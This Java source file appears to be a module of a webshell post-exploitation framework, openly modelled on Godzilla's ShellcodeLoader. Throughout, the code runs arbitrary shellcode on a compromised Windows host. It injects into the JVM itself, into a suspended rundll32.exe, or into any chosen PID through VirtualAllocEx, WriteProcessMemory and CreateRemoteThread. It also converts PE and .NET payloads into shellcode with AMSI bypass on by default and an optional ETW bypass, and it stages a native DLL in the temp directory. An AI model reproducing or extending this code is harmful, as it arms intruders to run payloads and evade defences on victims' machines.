package zq7kx.modules;

import java.io.ByteArrayOutputStream;
import java.io.File;
import java.io.FileInputStream;
import java.io.InputStream;
import java.util.LinkedHashMap;
import java.util.Locale;
import java.util.Map;

/**
 * ws-next runtime module: raw shellcode loader / process injector + PE / .NET conversion.
 *
 * Functional counterpart of Godzilla's ShellcodeLoader (GodzillaJna / AsmCodeLoad / PeLoader):
 *   - local : allocate RWX memory in the JVM process and start a thread
 *   - spawn : create the target process suspended (default rundll32.exe), inject the
 *             shellcode with VirtualAllocEx + WriteProcessMemory + CreateRemoteThread,
 *             and capture stdout/stderr through an inherited pipe
 *   - pid   : inject into an existing process (OpenProcess + CreateRemoteThread)
 *   - peToShellcode / dotnetToShellcode : convert PE / .NET assemblies into shellcode
 *     (stub32/64 + InvokeAssembly host, equivalent to GSL5 PeLoader)
 *
 * The native work is done by our own embedded JNI helper (lib64.dat), so no
 * GodzillaJna.jar / jnidispatch.dll is dropped on the target. The 533504-byte random prefix
 * and pipe capture follow GodzillaJna's loadAsmBin(excuteFile, shellcode, readWaitTime).
 * Passing a PE or .NET assembly as input (shellcodeBase64 / shellcodeFile / peBase64 /
 * peFile / assemblyBase64 / assemblyFile) converts it automatically before loading.
 */
public class ShellcodeModule {

    private static final Object LOCK = new Object();
    private static boolean nativeTried = false;
    private static String nativeError = "";
    private static final int PAD_LEN = 533504;

    private static final String[] SHELLCODE_B64_KEYS = {
        "shellcodeBase64", "payloadBase64", "scBase64", "base64", "shellcode_b64"
    };
    private static final String[] SHELLCODE_HEX_KEYS = {"shellcodeHex", "shellHex", "hex"};
    private static final String[] SHELLCODE_FILE_KEYS = {"shellcodeFile", "shellcodePath", "file", "path"};
    private static final String[] PE_B64_KEYS = {"peBase64", "exeBase64", "pe_b64"};
    private static final String[] PE_HEX_KEYS = {"peHex", "exeHex"};
    private static final String[] PE_FILE_KEYS = {"peFile", "pePath", "exePath", "pe_file"};
    private static final String[] NET_B64_KEYS = {"assemblyBase64", "dotnetBase64", "assemblyBytes", "netBase64"};
    private static final String[] NET_HEX_KEYS = {"assemblyHex", "dotnetHex"};
    private static final String[] NET_FILE_KEYS = {"assemblyFile", "dotnetFile", "assemblyPath", "dotnetPath"};
    private static final String[] GENERIC_PLAIN_KEYS = {"shellcode", "payload", "data", "bytes"};

    /*__NATIVE_DLL_B64_START__*/
    private static final String[] NATIVE_B64 = new String[] {
        "",
    };
    /*__NATIVE_DLL_B64_END__*/

    /*__MODASSETS_B64_START__*/
    private static final String[] STUB64_B64 = new String[] {
        "",
    };
    private static final String[] STUB32_B64 = new String[] {
        "",
    };
    private static final String[] INVOKE64_B64 = new String[] {
        "",
    };
    private static final String[] INVOKE32_B64 = new String[] {
        "",
    };
    /*__MODASSETS_B64_END__*/

    private static native Object[] loadLocalNative(byte[] shellcode, int waitMs);
    private static native Object[] spawnInjectNative(String exe, byte[] shellcode,
                                                      int readWaitMs, boolean terminate);
    private static native Object[] injectPidNative(int pid, byte[] shellcode, int waitMs);
    private static native Object[] peToShellcodeNative(byte[] pe, byte[] stub64,
                                                       byte[] stub32, byte[] append);
    private static native Object[] dotnetToShellcodeNative(byte[] netPe, byte[] key,
            String commandLine, boolean is64, boolean bypassEtw, boolean bypassAmsi,
            byte[] stub64, byte[] stub32, byte[] invoke64, byte[] invoke32);

    private static boolean isWindowsX64() {
        String os = System.getProperty("os.name", "").toLowerCase(Locale.ROOT);
        String arch = System.getProperty("os.arch", "").toLowerCase(Locale.ROOT);
        return os.contains("windows") && (arch.equals("amd64") || arch.equals("x86_64"));
    }

    private static synchronized void ensureNative() {
        if (nativeTried) {
            if (nativeError.length() > 0) {
                throw new IllegalStateException(nativeError);
            }
            return;
        }
        nativeTried = true;
        try {
            if (!isWindowsX64()) {
                throw new IllegalStateException("shellcode native helper requires Windows x64 JVM (current: "
                        + System.getProperty("os.name", "") + "/" + System.getProperty("os.arch", "") + ")");
            }
            byte[] dll = loadAsset("lib64.dat", NATIVE_B64);
            // Deterministic name so TokenManagerModule shares the same loaded DLL image / token globals.
            File dir = new File(System.getProperty("java.io.tmpdir", "."));
            File f = new File(dir, "cache_x64_" + dll.length + ".dll");
            if (!f.isFile() || f.length() != dll.length) {
                File tmp = new File(dir, f.getName() + "." + System.nanoTime() + ".tmp");
                java.io.FileOutputStream fos = new java.io.FileOutputStream(tmp);
                try {
                    fos.write(dll);
                } finally {
                    try {
                        fos.close();
                    } catch (Throwable ignore) {
                    }
                }
                if (!tmp.renameTo(f)) {
                    if (!f.isFile() || f.length() != dll.length) {
                        tmp.delete();
                        throw new IllegalStateException("cannot stage native helper: " + f.getAbsolutePath());
                    }
                    tmp.delete();
                }
            }
            try {
                System.load(f.getAbsolutePath());
            } catch (UnsatisfiedLinkError ule) {
                String m = String.valueOf(ule.getMessage());
                if (m == null || m.indexOf("already loaded") < 0) throw ule;
            }
        } catch (Throwable t) {
            nativeError = "native shellcode helper load failed: " + t;
            throw new IllegalStateException(nativeError);
        }
    }

    /**
     * Resolve an embedded asset: prefer the shared registry uploaded once per runtime
     * (see WsDriver::ensure_assets), otherwise decode the legacy inline copy.
     */
    private static byte[] loadAsset(String name, String[] inlineChunks) throws Exception {
        byte[] shared = zq7kx.WsRuntime.asset(name);
        if (shared != null && shared.length > 0) {
            return shared;
        }
        return decodeInline(inlineChunks);
    }

    private static byte[] decodeInline(String[] chunks) throws Exception {
        if (chunks == null || chunks.length == 0 || chunks[0].length() == 0) {
            throw new IllegalStateException("missing embedded asset");
        }
        String b64;
        if (chunks.length == 1) {
            b64 = chunks[0];
        } else {
            StringBuilder sb = new StringBuilder();
            for (int i = 0; i < chunks.length; i++) {
                sb.append(chunks[i]);
            }
            b64 = sb.toString();
        }
        byte[] packed = zq7kx.Wb64.decode(b64);
        java.util.zip.GZIPInputStream gis = new java.util.zip.GZIPInputStream(
                new java.io.ByteArrayInputStream(packed));
        ByteArrayOutputStream bos = new ByteArrayOutputStream();
        byte[] buf = new byte[8192];
        int n;
        while ((n = gis.read(buf)) != -1) {
            if (n > 0) {
                bos.write(buf, 0, n);
            }
        }
        gis.close();
        return bos.toByteArray();
    }

    public Object info(Map args) {
        Map<String, Object> out = new LinkedHashMap<String, Object>();
        boolean win64 = isWindowsX64();
        boolean nativeLoaded = false;
        String nativeError = "";
        if (win64) {
            try {
                ensureNative();
                nativeLoaded = true;
            } catch (Throwable t) {
                nativeError = String.valueOf(t.getMessage());
            }
        } else {
            nativeError = "native shellcode helper requires Windows x64 JVM (current: "
                    + System.getProperty("os.name", "") + "/"
                    + System.getProperty("os.arch", "") + ")";
        }
        boolean supported = win64 && nativeLoaded;
        out.put("success", Boolean.TRUE);
        out.put("module", "shellcode");
        out.put("typeName", "ShellcodeModule");
        out.put("methods", new String[] {"info", "run", "execute", "load", "loadAsmBin",
                "local", "spawn", "inject", "injectPid", "peToShellcode", "dotnetToShellcode"});
        out.put("modes", new String[] {"local", "spawn", "pid"});
        out.put("supported", Boolean.valueOf(supported));
        out.put("nativeLoaded", Boolean.valueOf(nativeLoaded));
        out.put("arch", win64 ? "x64" : System.getProperty("os.arch", ""));
        out.put("stdoutCapture", Boolean.TRUE);
        out.put("padLength", Integer.valueOf(PAD_LEN));
        out.put("supportsPeToShellcode", Boolean.TRUE);
        out.put("supportsDotnetToShellcode", Boolean.TRUE);
        java.util.List<Object> assets = new java.util.ArrayList<Object>();
        String[] names = {"lib64.dat", "s64.dat", "s32.dat",
                "i64.dat", "i32.dat"};
        for (int i = 0; i < names.length; i++) {
            if (zq7kx.WsRuntime.asset(names[i]) != null) {
                assets.add(names[i]);
            }
        }
        out.put("assets", assets);
        if (!supported) {
            out.put("reason", nativeError.length() > 0
                    ? nativeError : "native shellcode helper requires Windows x64 JVM");
        }
        return out;
    }

    public Object run(Map args) {
        return executeInternal(args, null);
    }

    public Object execute(Map args) {
        return executeInternal(args, null);
    }

    public Object load(Map args) {
        return executeInternal(args, null);
    }

    public Object loadAsmBin(Map args) {
        return executeInternal(args, null);
    }

    public Object inject(Map args) {
        return executeInternal(args, null);
    }

    public Object local(Map args) {
        return executeInternal(args, "local");
    }

    public Object spawn(Map args) {
        return executeInternal(args, "spawn");
    }

    public Object injectPid(Map args) {
        return executeInternal(args, "pid");
    }

    /** Convert a PE (exe/dll) into position-independent shellcode; returns shellcodeBase64. */
    public Object peToShellcode(Map args) {
        Map<String, Object> out = new LinkedHashMap<String, Object>();
        try {
            ensureNative();
            Object[] in = loadInput(args, "pe");
            byte[] inBytes = (byte[]) in[0];
            Object[] c = convertPe(inBytes);
            boolean ok = Boolean.TRUE.equals(c[0]);
            byte[] sc = (byte[]) c[1];
            String log = c[2] != null ? String.valueOf(c[2]) : "";
            String err = c[3] != null ? String.valueOf(c[3]) : "";
            out.put("peSize", Integer.valueOf(inBytes.length));
            out.put("log", log);
            if (!ok) {
                putConvertError(out, "PE_CONVERT_ERROR", err, log);
                return out;
            }
            out.put("success", Boolean.TRUE);
            out.put("shellcodeSize", Integer.valueOf(sc.length));
            out.put("shellcodeBase64", zq7kx.Wb64.encodeToString(sc));
        } catch (Throwable t) {
            putConvertError(out, "PE_CONVERT_ERROR", String.valueOf(t.getMessage()), "");
        }
        return out;
    }

    /** Convert a .NET assembly into shellcode via the embedded InvokeAssembly host. */
    public Object dotnetToShellcode(Map args) {
        Map<String, Object> out = new LinkedHashMap<String, Object>();
        try {
            ensureNative();
            Object[] in = loadInput(args, "dotnet");
            byte[] inBytes = (byte[]) in[0];
            Object[] c = convertDotnet(inBytes, args);
            boolean ok = Boolean.TRUE.equals(c[0]);
            byte[] sc = (byte[]) c[1];
            String log = c[2] != null ? String.valueOf(c[2]) : "";
            String err = c[3] != null ? String.valueOf(c[3]) : "";
            out.put("assemblySize", Integer.valueOf(inBytes.length));
            out.put("log", log);
            if (!ok) {
                putConvertError(out, "DOTNET_CONVERT_ERROR", err, log);
                return out;
            }
            out.put("is64", Boolean.valueOf(boolArg(args, new String[] {"is64", "x64", "is64Bit"}, isWindowsX64())));
            out.put("commandLine", strArg(args, new String[] {"commandLine", "assemblyArgs", "args",
                    "cmd", "command"}, ""));
            out.put("success", Boolean.TRUE);
            out.put("shellcodeSize", Integer.valueOf(sc.length));
            out.put("shellcodeBase64", zq7kx.Wb64.encodeToString(sc));
        } catch (Throwable t) {
            putConvertError(out, "DOTNET_CONVERT_ERROR", String.valueOf(t.getMessage()), "");
        }
        return out;
    }

    private static void putConvertError(Map<String, Object> out, String code, String msg, String log) {
        out.put("success", Boolean.FALSE);
        Map<String, Object> e = new LinkedHashMap<String, Object>();
        e.put("code", code);
        e.put("message", msg != null && msg.length() > 0 ? msg : "conversion failed");
        out.put("error", e);
        out.put("message", e.get("message"));
        if (log != null && log.length() > 0) {
            out.put("log", log);
        }
    }

    private Object executeInternal(Map args, String methodHint) {
        Map<String, Object> out = new LinkedHashMap<String, Object>();
        String mode = "";
        String exe = "";
        int pid = -1;
        int readWait = 3000;
        try {
            ensureNative();
            Object[] in = loadInput(args, null);
            byte[] inBytes = (byte[]) in[0];
            String inKind = String.valueOf(in[1]);
            byte[] shellcode;
            String convertedFrom = null;
            String convertLog = "";
            if ("pe".equals(inKind)) {
                boolean pe64 = peIs64(inBytes);
                boolean host64 = isWindowsX64();
                if (pe64 != host64) {
                    throw new IllegalArgumentException("architecture mismatch: host " + (host64 ? "x64" : "x86")
                            + " JVM cannot load " + (pe64 ? "x64" : "x86") + " PE shellcode");
                }
                Object[] c = convertPe(inBytes);
                boolean ok = Boolean.TRUE.equals(c[0]);
                byte[] sc = (byte[]) c[1];
                convertLog = c[2] != null ? String.valueOf(c[2]) : "";
                String cerr = c[3] != null ? String.valueOf(c[3]) : "";
                if (!ok) {
                    putConvertError(out, "PE_CONVERT_ERROR", cerr, convertLog);
                    out.put("module", "shellcode");
                    out.put("mode", mode);
                    return out;
                }
                shellcode = sc;
                convertedFrom = "pe";
            } else if ("dotnet".equals(inKind)) {
                Object[] c = convertDotnet(inBytes, args);
                boolean ok = Boolean.TRUE.equals(c[0]);
                byte[] sc = (byte[]) c[1];
                convertLog = c[2] != null ? String.valueOf(c[2]) : "";
                String cerr = c[3] != null ? String.valueOf(c[3]) : "";
                if (!ok) {
                    putConvertError(out, "DOTNET_CONVERT_ERROR", cerr, convertLog);
                    out.put("module", "shellcode");
                    out.put("mode", mode);
                    return out;
                }
                shellcode = sc;
                convertedFrom = "dotnet";
            } else {
                shellcode = inBytes;
            }

            String typeArg = strArg(args, new String[] {"type", "mode", "target"}, "");
            mode = normalizeMode(typeArg, methodHint);
            exe = strArg(args, new String[] {"excuteFile", "executeFile", "spawnTo", "exe",
                    "process", "command"}, "").trim();
            pid = intArg(args, new String[] {"pid", "processId", "targetPid"}, -1);
            readWait = intArg(args, new String[] {"readWaitTime", "readWait", "waitMs", "timeout"}, 3000);
            if (readWait < 0) {
                readWait = 0;
            }
            if (readWait > 60000) {
                readWait = 60000;
            }
            boolean terminate = boolArg(args, new String[] {"terminate", "killAfter", "kill"}, false);

            if (mode.length() == 0) {
                if (pid > 0) {
                    mode = "pid";
                } else if (exe.length() > 0) {
                    mode = "spawn";
                } else {
                    mode = "local";
                }
            }
            if ("spawn".equals(mode) && exe.length() == 0) {
                exe = defaultSpawnTo();
            }

            Object[] r;
            synchronized (LOCK) {
                if ("local".equals(mode)) {
                    int localWait = intArg(args, new String[] {"waitMs", "wait", "readWaitTime"}, 0);
                    if (localWait < 0) {
                        localWait = 0;
                    }
                    if (localWait > 60000) {
                        localWait = 60000;
                    }
                    r = loadLocalNative(shellcode, localWait);
                    out.put("waitMs", Integer.valueOf(localWait));
                } else if ("spawn".equals(mode)) {
                    r = spawnInjectNative(exe, shellcode, readWait, terminate);
                    out.put("excuteFile", exe);
                    out.put("readWaitTime", Integer.valueOf(readWait));
                    out.put("terminate", Boolean.valueOf(terminate));
                } else if ("pid".equals(mode)) {
                    if (pid <= 0) {
                        throw new IllegalArgumentException("pid is required for mode=pid");
                    }
                    r = injectPidNative(pid, shellcode, readWait);
                    out.put("pid", Integer.valueOf(pid));
                    out.put("readWaitTime", Integer.valueOf(readWait));
                } else {
                    throw new IllegalArgumentException("unsupported shellcode mode: " + mode);
                }
            }

            boolean ok = r != null && r.length > 0 && Boolean.TRUE.equals(r[0]);
            byte[] outputBytes = r != null && r.length > 1 ? (byte[]) r[1] : null;
            String err = r != null && r.length > 2 && r[2] != null ? String.valueOf(r[2]) : "";

            out.put("success", Boolean.valueOf(ok));
            out.put("module", "shellcode");
            out.put("mode", mode);
            out.put("shellcodeSize", Integer.valueOf(shellcode.length));
            if (convertedFrom != null) {
                out.put("convertedFrom", convertedFrom);
                if (convertLog.length() > 0) {
                    out.put("convertLog", convertLog);
                }
            }
            if (outputBytes != null && outputBytes.length > 0) {
                out.put("output", decodeOutput(outputBytes));
                out.put("outputBase64", zq7kx.Wb64.encodeToString(outputBytes));
            } else {
                out.put("output", "");
            }
            if (!ok) {
                Map<String, Object> e = new LinkedHashMap<String, Object>();
                e.put("code", "SHELLCODE_ERROR");
                e.put("message", err.length() > 0 ? err : "shellcode loader failed");
                out.put("error", e);
                out.put("message", e.get("message"));
            }
        } catch (Throwable t) {
            Map<String, Object> e = new LinkedHashMap<String, Object>();
            e.put("code", "SHELLCODE_ERROR");
            e.put("message", String.valueOf(t.getMessage()));
            out.put("success", Boolean.FALSE);
            out.put("module", "shellcode");
            out.put("mode", mode);
            if (exe.length() > 0) {
                out.put("excuteFile", exe);
            }
            if (pid > 0) {
                out.put("pid", Integer.valueOf(pid));
            }
            out.put("error", e);
            out.put("message", e.get("message"));
        }
        return out;
    }

    /** returns { Boolean ok, byte[] shellcode, String log, String err } */
    private static Object[] convertPe(byte[] pe) {
        boolean ok = false;
        byte[] sc = null;
        String log = "";
        String err = "";
        try {
            Object[] r = peToShellcodeNative(pe, loadAsset("s64.dat", STUB64_B64), loadAsset("s32.dat", STUB32_B64),
                    new byte[0]);
            ok = r != null && r.length > 0 && Boolean.TRUE.equals(r[0]);
            sc = r != null && r.length > 1 ? (byte[]) r[1] : null;
            log = r != null && r.length > 2 && r[2] != null ? String.valueOf(r[2]) : "";
            err = r != null && r.length > 3 && r[3] != null ? String.valueOf(r[3]) : "";
            if (ok && (sc == null || sc.length == 0)) {
                ok = false;
                err = "PE converter returned empty shellcode";
            }
        } catch (Throwable t) {
            ok = false;
            err = String.valueOf(t.getMessage());
        }
        return new Object[] {Boolean.valueOf(ok), sc, log, err};
    }

    /** returns { Boolean ok, byte[] shellcode, String log, String err } */
    private static Object[] convertDotnet(byte[] net, Map args) {
        boolean ok = false;
        byte[] sc = null;
        String log = "";
        String err = "";
        try {
            boolean is64 = boolArg(args, new String[] {"is64", "x64", "is64Bit"}, isWindowsX64());
            boolean bypassEtw = boolArg(args, new String[] {"bypassEtw", "bypassETW", "etw"}, false);
            boolean bypassAmsi = boolArg(args, new String[] {"bypassAmsi", "bypassAMSI", "bypassAsmi",
                    "bypass_asmi", "amsi"}, true);
            String cmd = strArg(args, new String[] {"commandLine", "assemblyArgs", "args", "cmd",
                    "command"}, "");
            if (cmd == null) {
                cmd = "";
            }
            byte[] key = netKey();
            Object[] r = dotnetToShellcodeNative(net, key, cmd, is64, bypassEtw, bypassAmsi,
                    loadAsset("s64.dat", STUB64_B64), loadAsset("s32.dat", STUB32_B64),
                    loadAsset("i64.dat", INVOKE64_B64), loadAsset("i32.dat", INVOKE32_B64));
            ok = r != null && r.length > 0 && Boolean.TRUE.equals(r[0]);
            sc = r != null && r.length > 1 ? (byte[]) r[1] : null;
            log = r != null && r.length > 2 && r[2] != null ? String.valueOf(r[2]) : "";
            err = r != null && r.length > 3 && r[3] != null ? String.valueOf(r[3]) : "";
            if (ok && (sc == null || sc.length == 0)) {
                ok = false;
                err = ".NET converter returned empty shellcode";
            }
        } catch (Throwable t) {
            ok = false;
            err = String.valueOf(t.getMessage());
        }
        return new Object[] {Boolean.valueOf(ok), sc, log, err};
    }

    /** Random xor key (7..60 bytes of 0x0a, matching GSL5's dotnetPeToShellcode). */
    private static byte[] netKey() {
        int n = 7 + new java.util.Random(System.nanoTime()).nextInt(54);
        byte[] key = new byte[n];
        for (int i = 0; i < n; i++) {
            key[i] = 10;
        }
        return key;
    }

    private static String normalizeMode(String raw, String hint) {
        String s = raw == null ? "" : raw.trim().toLowerCase(Locale.ROOT);
        if (s.length() == 0) {
            s = hint == null ? "" : hint.toLowerCase(Locale.ROOT);
        }
        if (s.length() == 0) {
            return "";
        }
        if (s.equals("start") || s.equals("spawn") || s.equals("process") || s.equals("exe")
                || s.equals("rundll32")) {
            return "spawn";
        }
        if (s.equals("local") || s.equals("self") || s.equals("inproc") || s.equals("inline")
                || s.equals("thread")) {
            return "local";
        }
        if (s.equals("pid") || s.equals("injectpid") || s.equals("inject_pid")) {
            return "pid";
        }
        return s;
    }

    private static String defaultSpawnTo() {
        String arch = System.getProperty("os.arch", "").toLowerCase(Locale.ROOT);
        if (arch.equals("x86") || arch.equals("i386")) {
            return "C:\\Windows\\SysWOW64\\rundll32.exe";
        }
        return "C:\\Windows\\System32\\rundll32.exe";
    }

    private static boolean hasAny(Map args, String[] keys) {
        if (args == null) {
            return false;
        }
        for (int i = 0; i < keys.length; i++) {
            Object v = args.get(keys[i]);
            if (v != null && String.valueOf(v).trim().length() > 0) {
                return true;
            }
        }
        return false;
    }

    /** returns { byte[] bytes, String kind } */
    private static Object[] loadInput(Map args, String forcedKind) throws Exception {
        if ("pe".equals(forcedKind)) {
            byte[] b;
            if (hasAny(args, PE_B64_KEYS) || hasAny(args, PE_HEX_KEYS) || hasAny(args, PE_FILE_KEYS)) {
                b = readBytes(args, PE_B64_KEYS, PE_HEX_KEYS, PE_FILE_KEYS, null);
            } else {
                b = readBytes(args, SHELLCODE_B64_KEYS, SHELLCODE_HEX_KEYS, SHELLCODE_FILE_KEYS, null);
            }
            return new Object[] {b, "pe"};
        }
        if ("dotnet".equals(forcedKind)) {
            byte[] b;
            if (hasAny(args, NET_B64_KEYS) || hasAny(args, NET_HEX_KEYS) || hasAny(args, NET_FILE_KEYS)) {
                b = readBytes(args, NET_B64_KEYS, NET_HEX_KEYS, NET_FILE_KEYS, null);
            } else {
                b = readBytes(args, SHELLCODE_B64_KEYS, SHELLCODE_HEX_KEYS, SHELLCODE_FILE_KEYS, null);
            }
            return new Object[] {b, "dotnet"};
        }
        if (hasAny(args, PE_B64_KEYS) || hasAny(args, PE_HEX_KEYS) || hasAny(args, PE_FILE_KEYS)) {
            return new Object[] {readBytes(args, PE_B64_KEYS, PE_HEX_KEYS, PE_FILE_KEYS, null), "pe"};
        }
        if (hasAny(args, NET_B64_KEYS) || hasAny(args, NET_HEX_KEYS) || hasAny(args, NET_FILE_KEYS)) {
            return new Object[] {readBytes(args, NET_B64_KEYS, NET_HEX_KEYS, NET_FILE_KEYS, null), "dotnet"};
        }
        byte[] b = readBytes(args, SHELLCODE_B64_KEYS, SHELLCODE_HEX_KEYS, SHELLCODE_FILE_KEYS,
                GENERIC_PLAIN_KEYS);
        return new Object[] {b, detectKind(b)};
    }

    /**
     * Read input bytes from hex keys, base64 keys, optional generic plain keys (hex/base64), or
     * a file path key (read locally on the target).
     */
    private static byte[] readBytes(Map args, String[] b64Keys, String[] hexKeys, String[] fileKeys,
                                    String[] plainKeys) throws Exception {
        if (args == null) {
            throw new IllegalArgumentException("shellcode / PE / assembly input is required");
        }
        // Large payloads are staged on the target as a memfile by the driver and referenced by name.
        String memFile = strArg(args, new String[] {"memfile", "memFile", "mem_file"}, "");
        if (memFile.trim().length() > 0) {
            byte[] mf = zq7kx.WsRuntime.takeAsset(memFile.trim());
            if (mf == null || mf.length == 0) {
                throw new IllegalArgumentException("memfile not found on target: " + memFile.trim());
            }
            return mf;
        }
        String hex = strArg(args, hexKeys, "");
        if (hex.trim().length() > 0) {
            return hexBytes(hex);
        }
        String b64 = strArg(args, b64Keys, "");
        if (b64.trim().length() > 0) {
            byte[] b = zq7kx.Wb64.decode(b64.replaceAll("\\s+", ""));
            if (b != null && b.length > 0) {
                return b;
            }
        }
        if (plainKeys != null) {
            String plain = strArg(args, plainKeys, "");
            if (plain.trim().length() > 0) {
                String t = plain.trim();
                if (looksHex(t)) {
                    return hexBytes(t);
                }
                try {
                    byte[] b = zq7kx.Wb64.decode(t.replaceAll("\\s+", ""));
                    if (b != null && b.length > 0) {
                        return b;
                    }
                } catch (Throwable ignore) {
                    // not base64 either; fall through
                }
            }
        }
        String file = strArg(args, fileKeys, "");
        if (file.trim().length() > 0) {
            File f = new File(file.trim());
            if (!f.isFile()) {
                throw new IllegalArgumentException("input file not found: " + file.trim());
            }
            return readAllBytes(f);
        }
        throw new IllegalArgumentException("input bytes required (base64 / hex / file)");
    }

    /** Detect whether raw bytes are a .NET assembly, a native PE, or raw shellcode. */
    private static String detectKind(byte[] b) {
        try {
            // Already converted output starts with the MZER redirector: keep it as shellcode.
            if (b != null && b.length >= 4 && b[0] == 'M' && b[1] == 'Z' && b[2] == 'E' && b[3] == 'R') {
                return "shellcode";
            }
            if (b != null && b.length >= 64 && (b[0] & 0xff) == 'M' && (b[1] & 0xff) == 'Z') {
                int lfanew = le32(b, 0x3c);
                if (lfanew > 0 && lfanew + 26 <= b.length
                        && b[lfanew] == 'P' && b[lfanew + 1] == 'E'
                        && b[lfanew + 2] == 0 && b[lfanew + 3] == 0) {
                    int magic = le16(b, lfanew + 24);
                    int dd = -1;
                    if (magic == 0x20b) {
                        dd = lfanew + 24 + 112;
                    } else if (magic == 0x10b) {
                        dd = lfanew + 24 + 96;
                    }
                    if (dd > 0 && dd + 15 * 8 + 4 <= b.length) {
                        if (le32(b, dd + 14 * 8) != 0) {
                            return "dotnet";
                        }
                    }
                    return "pe";
                }
            }
        } catch (Throwable ignore) {
        }
        return "shellcode";
    }

    private static boolean peIs64(byte[] pe) {
        int lfanew = le32(pe, 0x3c);
        int magic = le16(pe, lfanew + 24);
        if (magic == 0x20b) {
            return true;
        }
        if (magic == 0x10b) {
            return false;
        }
        throw new IllegalArgumentException("unsupported PE optional header magic: 0x" + Integer.toHexString(magic));
    }

    private static int le16(byte[] b, int off) {
        return (b[off] & 0xff) | ((b[off + 1] & 0xff) << 8);
    }

    private static int le32(byte[] b, int off) {
        return (b[off] & 0xff) | ((b[off + 1] & 0xff) << 8)
                | ((b[off + 2] & 0xff) << 16) | ((b[off + 3] & 0xff) << 24);
    }

    private static boolean looksHex(String s) {
        int digits = 0;
        String t = s.trim();
        if (t.startsWith("0x") || t.startsWith("0X")) {
            t = t.substring(2);
        }
        if (t.length() == 0) {
            return false;
        }
        for (int i = 0; i < t.length(); i++) {
            char c = t.charAt(i);
            if (c == ' ' || c == '\t' || c == '\r' || c == '\n' || c == ',' || c == 'x'
                    || c == 'X') {
                continue;
            }
            if (Character.digit(c, 16) < 0) {
                return false;
            }
            digits++;
        }
        return digits > 0 && (digits % 2) == 0;
    }

    private static byte[] hexBytes(String hex) {
        String t = hex.trim();
        if (t.startsWith("0x") || t.startsWith("0X")) {
            t = t.substring(2);
        }
        int digits = 0;
        for (int i = 0; i < t.length(); i++) {
            if (Character.digit(t.charAt(i), 16) >= 0) {
                digits++;
            }
        }
        if (digits == 0 || (digits % 2) != 0) {
            throw new IllegalArgumentException("invalid hex shellcode");
        }
        byte[] out = new byte[digits / 2];
        int hi = -1;
        int idx = 0;
        for (int i = 0; i < t.length(); i++) {
            char c = t.charAt(i);
            int d = Character.digit(c, 16);
            if (d < 0) {
                continue;
            }
            if (hi < 0) {
                hi = d;
            } else {
                out[idx++] = (byte) ((hi << 4) | d);
                hi = -1;
            }
        }
        return out;
    }

    private static byte[] readAllBytes(File f) throws Exception {
        InputStream in = new FileInputStream(f);
        try {
            ByteArrayOutputStream bos = new ByteArrayOutputStream();
            byte[] buf = new byte[8192];
            int n;
            while ((n = in.read(buf)) != -1) {
                if (n > 0) {
                    bos.write(buf, 0, n);
                }
            }
            return bos.toByteArray();
        } finally {
            try {
                in.close();
            } catch (Throwable ignore) {
            }
        }
    }

    private static String decodeOutput(byte[] b) {
        try {
            java.nio.charset.CharsetDecoder dec = java.nio.charset.Charset.forName("UTF-8")
                    .newDecoder()
                    .onMalformedInput(java.nio.charset.CodingErrorAction.REPORT)
                    .onUnmappableCharacter(java.nio.charset.CodingErrorAction.REPORT);
            return dec.decode(java.nio.ByteBuffer.wrap(b)).toString();
        } catch (Throwable t) {
            try {
                return new String(b, "GB18030");
            } catch (Throwable t2) {
                return new String(b);
            }
        }
    }

    private static String strArg(Map args, String[] keys, String def) {
        if (args == null) {
            return def;
        }
        for (int i = 0; i < keys.length; i++) {
            Object v = args.get(keys[i]);
            if (v != null) {
                return String.valueOf(v);
            }
        }
        return def;
    }

    private static int intArg(Map args, String[] keys, int def) {
        if (args == null) {
            return def;
        }
        for (int i = 0; i < keys.length; i++) {
            Object v = args.get(keys[i]);
            if (v == null) {
                continue;
            }
            try {
                return Integer.parseInt(String.valueOf(v).trim());
            } catch (Throwable ignore) {
                continue;
            }
        }
        return def;
    }

    private static boolean boolArg(Map args, String[] keys, boolean def) {
        if (args == null) {
            return def;
        }
        for (int i = 0; i < keys.length; i++) {
            Object v = args.get(keys[i]);
            if (v == null) {
                continue;
            }
            if (v instanceof Boolean) {
                return ((Boolean) v).booleanValue();
            }
            String s = String.valueOf(v).trim().toLowerCase(Locale.ROOT);
            if (s.equals("true") || s.equals("1") || s.equals("yes")) {
                return true;
            }
            if (s.equals("false") || s.equals("0") || s.equals("no")) {
                return false;
            }
        }
        return def;
    }
}
